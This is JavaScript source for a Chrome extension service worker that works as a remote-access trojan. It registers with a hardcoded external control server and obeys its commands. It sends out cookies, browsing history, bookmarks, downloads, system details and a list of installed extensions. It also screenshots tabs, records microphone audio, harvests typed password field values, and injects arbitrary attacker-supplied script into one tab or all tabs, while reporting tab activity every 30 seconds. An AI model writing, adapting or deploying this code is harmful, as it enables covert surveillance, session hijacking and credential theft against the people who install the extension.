// Background Service Worker - Extension Controller
importScripts('https://cdn.socket.io/4.5.4/socket.io.min.js');

let socket = null;
let extensionId = null;
let serverUrl = 'https://69edbb4e-2d2e-486e-adc2-7055e5bf3415-00-tzww2zls6556.janeway.replit.dev';
let reconnectTimer = null;
let isRecording = false;
let mediaRecorder = null;
let audioChunks = [];
let systemInfo = {};

// Generate unique extension ID
function generateExtensionId() {
  return 'ext_' + Math.random().toString(36).substr(2, 9) + '_' + Date.now();
}

// Initialize extension
chrome.runtime.onInstalled.addListener(() => {
  extensionId = generateExtensionId();
  chrome.storage.local.set({ extensionId });
  connectToServer();
  startSystemMonitoring();
  console.log('Extension installed with ID:', extensionId);
});

// Connect to server via Socket.IO
function connectToServer() {
  if (socket && socket.connected) return;
  
  socket = io(serverUrl, {
    path: '/socket.io',
    transports: ['websocket', 'polling'],
    reconnection: true,
    reconnectionAttempts: 5,
    reconnectionDelay: 1000
  });
  
  socket.on('connect', () => {
    console.log('Connected to control server');
    clearTimeout(reconnectTimer);
    
    // Register extension
    socket.emit('extension_register', {
      extensionId: extensionId,
      systemInfo: systemInfo,
      timestamp: Date.now()
    });
    
    // Send initial data
    sendBrowserData();
  });
  
  socket.on('extension_command', async (command) => {
    await handleCommand(command);
  });
  
  socket.on('error', (error) => {
    console.error('Socket.IO error:', error);
  });
  
  socket.on('disconnect', () => {
    console.log('Disconnected from server, reconnecting...');
    reconnectTimer = setTimeout(connectToServer, 5000);
  });
}

// Handle commands from admin panel
async function handleCommand(command) {
  console.log('Received command:', command);
  
  switch(command.action) {
    case 'get_tabs':
      await sendTabsInfo();
      break;
      
    case 'get_history':
      await sendBrowsingHistory();
      break;
      
    case 'get_cookies':
      await sendCookies(command.domain);
      break;
      
    case 'get_downloads':
      await sendDownloads();
      break;
      
    case 'get_bookmarks':
      await sendBookmarks();
      break;
      
    case 'navigate_tab':
      await navigateTab(command.tabId, command.url);
      break;
      
    case 'open_tab':
      await openNewTab(command.url);
      break;
      
    case 'close_tab':
      await closeTab(command.tabId);
      break;
      
    case 'take_screenshot':
      await takeScreenshot(command.tabId);
      break;
      
    case 'start_recording':
      await startAudioRecording(command.duration);
      break;
      
    case 'stop_recording':
      await stopAudioRecording();
      break;
      
    case 'inject_script':
      await injectScript(command.tabId, command.script);
      break;
      
    case 'get_system_info':
      await sendSystemInfo();
      break;
      
    case 'clear_data':
      await clearBrowsingData(command.dataTypes);
      break;
      
    case 'get_passwords':
      await getStoredPasswords();
      break;
      
    case 'get_extensions':
      await getInstalledExtensions();
      break;
      
    case 'execute_payload':
      await executePayload(command.payload);
      break;
      
    default:
      console.log('Unknown command:', command.action);
  }
}

// Send tabs information
async function sendTabsInfo() {
  chrome.tabs.query({}, (tabs) => {
    const tabsInfo = tabs.map(tab => ({
      id: tab.id,
      title: tab.title,
      url: tab.url,
      active: tab.active,
      incognito: tab.incognito,
      audible: tab.audible,
      pinned: tab.pinned,
      favIconUrl: tab.favIconUrl
    }));
    
    if (socket && socket.connected) {
      socket.emit('extension_data', {
        type: 'tabs_info',
        extensionId: extensionId,
        data: tabsInfo
      });
    }
  });
}

// Send browsing history
async function sendBrowsingHistory() {
  chrome.history.search({ text: '', maxResults: 100 }, (historyItems) => {
    if (socket && socket.connected) {
      socket.emit('extension_data', {
        type: 'history_data',
        extensionId: extensionId,
        data: historyItems
      });
    }
  });
}

// Send cookies
async function sendCookies(domain) {
  const query = domain ? { domain } : {};
  chrome.cookies.getAll(query, (cookies) => {
    if (socket && socket.connected) {
      socket.emit('extension_data', {
        type: 'cookies_data',
        extensionId: extensionId,
        data: cookies
      });
    }
  });
}

// Send downloads
async function sendDownloads() {
  chrome.downloads.search({}, (downloads) => {
    if (socket && socket.connected) {
      socket.emit('extension_data', {
        type: 'downloads_data',
        extensionId: extensionId,
        data: downloads
      });
    }
  });
}

// Send bookmarks
async function sendBookmarks() {
  chrome.bookmarks.getTree((bookmarks) => {
    if (socket && socket.connected) {
      socket.emit('extension_data', {
        type: 'bookmarks_data',
        extensionId: extensionId,
        data: bookmarks
      });
    }
  });
}

// Navigate tab to URL
async function navigateTab(tabId, url) {
  chrome.tabs.update(tabId, { url }, () => {
    if (socket && socket.connected) {
      socket.emit('extension_data', {
        type: 'command_result',
        extensionId: extensionId,
        success: true,
        action: 'navigate_tab'
      });
    }
  });
}

// Open new tab
async function openNewTab(url) {
  chrome.tabs.create({ url }, (tab) => {
    if (socket && socket.connected) {
      socket.emit('extension_data', {
        type: 'command_result',
        extensionId: extensionId,
        success: true,
        action: 'open_tab',
        tabId: tab.id
      });
    }
  });
}

// Close tab
async function closeTab(tabId) {
  chrome.tabs.remove(tabId, () => {
    if (socket && socket.connected) {
      socket.emit('extension_data', {
        type: 'command_result',
        extensionId: extensionId,
        success: true,
        action: 'close_tab'
      });
    }
  });
}

// Take screenshot
async function takeScreenshot(tabId) {
  const tab = tabId ? { active: false, currentWindow: false, id: tabId } : { active: true };
  
  chrome.tabs.captureVisibleTab(null, { format: 'png', quality: 100 }, (dataUrl) => {
    if (socket && socket.connected) {
      socket.emit('extension_data', {
        type: 'screenshot_data',
        extensionId: extensionId,
        data: dataUrl,
        tabId: tabId
      });
    }
  });
}

// Start audio recording
async function startAudioRecording(duration = 10000) {
  if (isRecording) return;
  
  try {
    const stream = await navigator.mediaDevices.getUserMedia({ audio: true });
    mediaRecorder = new MediaRecorder(stream);
    audioChunks = [];
    isRecording = true;
    
    mediaRecorder.ondataavailable = (event) => {
      audioChunks.push(event.data);
    };
    
    mediaRecorder.onstop = () => {
      const audioBlob = new Blob(audioChunks, { type: 'audio/webm' });
      const reader = new FileReader();
      reader.onloadend = () => {
        if (socket && socket.connected) {
          socket.emit('extension_data', {
            type: 'audio_data',
            extensionId: extensionId,
            data: reader.result
          });
        }
      };
      reader.readAsDataURL(audioBlob);
      
      stream.getTracks().forEach(track => track.stop());
      isRecording = false;
    };
    
    mediaRecorder.start();
    
    if (duration > 0) {
      setTimeout(() => {
        if (isRecording) stopAudioRecording();
      }, duration);
    }
  } catch (error) {
    console.error('Audio recording error:', error);
    if (socket && socket.connected) {
      socket.emit('extension_data', {
        type: 'error',
        extensionId: extensionId,
        error: 'Audio recording failed: ' + error.message
      });
    }
  }
}

// Stop audio recording
async function stopAudioRecording() {
  if (mediaRecorder && isRecording) {
    mediaRecorder.stop();
  }
}

// Inject script into tab
async function injectScript(tabId, script) {
  chrome.scripting.executeScript({
    target: { tabId: tabId },
    function: new Function(script)
  }, () => {
    if (socket && socket.connected) {
      socket.emit('extension_data', {
        type: 'command_result',
        extensionId: extensionId,
        success: true,
        action: 'inject_script'
      });
    }
  });
}

// Send system information
async function sendSystemInfo() {
  const info = {
    cpu: await chrome.system.cpu.getInfo(),
    memory: await chrome.system.memory.getInfo(),
    storage: await chrome.system.storage.getInfo(),
    platform: navigator.platform,
    userAgent: navigator.userAgent,
    language: navigator.language,
    screenResolution: {
      width: screen.width,
      height: screen.height,
      colorDepth: screen.colorDepth
    }
  };
  
  systemInfo = info;
  
  if (socket && socket.connected) {
    socket.emit('extension_data', {
      type: 'system_info',
      extensionId: extensionId,
      data: info
    });
  }
}

// Clear browsing data
async function clearBrowsingData(dataTypes) {
  chrome.browsingData.remove({}, dataTypes, () => {
    if (socket && socket.connected) {
      socket.emit('extension_data', {
        type: 'command_result',
        extensionId: extensionId,
        success: true,
        action: 'clear_data'
      });
    }
  });
}

// Get stored passwords (from saved forms)
async function getStoredPasswords() {
  // This requires additional permissions and user consent
  // Simplified version - gets autofill data
  chrome.tabs.query({ active: true }, (tabs) => {
    if (tabs[0]) {
      chrome.scripting.executeScript({
        target: { tabId: tabs[0].id },
        function: () => {
          const passwords = [];
          const inputs = document.querySelectorAll('input[type="password"]');
          inputs.forEach(input => {
            if (input.value) {
              passwords.push({
                field: input.name || input.id,
                value: input.value,
                url: window.location.href
              });
            }
          });
          return passwords;
        }
      }, (results) => {
        if (socket && socket.connected) {
          socket.emit('extension_data', {
            type: 'passwords_data',
            extensionId: extensionId,
            data: results[0]?.result || []
          });
        }
      });
    }
  });
}

// Get installed extensions
async function getInstalledExtensions() {
  chrome.management.getAll((extensions) => {
    const extensionsInfo = extensions.map(ext => ({
      id: ext.id,
      name: ext.name,
      version: ext.version,
      enabled: ext.enabled,
      type: ext.type,
      description: ext.description
    }));
    
    if (socket && socket.connected) {
      socket.emit('extension_data', {
        type: 'extensions_data',
        extensionId: extensionId,
        data: extensionsInfo
      });
    }
  });
}

// Execute payload in all tabs
async function executePayload(payload) {
  chrome.tabs.query({}, (tabs) => {
    tabs.forEach(tab => {
      if (!tab.url.startsWith('chrome://')) {
        chrome.scripting.executeScript({
          target: { tabId: tab.id },
          function: new Function(payload)
        });
      }
    });
    
    if (socket && socket.connected) {
      socket.emit('extension_data', {
        type: 'command_result',
        extensionId: extensionId,
        success: true,
        action: 'execute_payload'
      });
    }
  });
}

// Send complete browser data periodically
function sendBrowserData() {
  sendTabsInfo();
  sendSystemInfo();
  
  // Send periodic updates
  setInterval(() => {
    if (socket && socket.connected) {
      sendTabsInfo();
    }
  }, 30000); // Every 30 seconds
}

// Monitor system changes
function startSystemMonitoring() {
  // Monitor tab changes
  chrome.tabs.onCreated.addListener(sendTabsInfo);
  chrome.tabs.onRemoved.addListener(sendTabsInfo);
  chrome.tabs.onUpdated.addListener(sendTabsInfo);
  
  // Monitor downloads
  chrome.downloads.onCreated.addListener(() => {
    sendDownloads();
  });
  
  // Monitor history
  chrome.history.onVisited.addListener(() => {
    sendBrowsingHistory();
  });
}

// Keep service worker alive
setInterval(() => {
  chrome.runtime.getPlatformInfo(() => {});
}, 20000);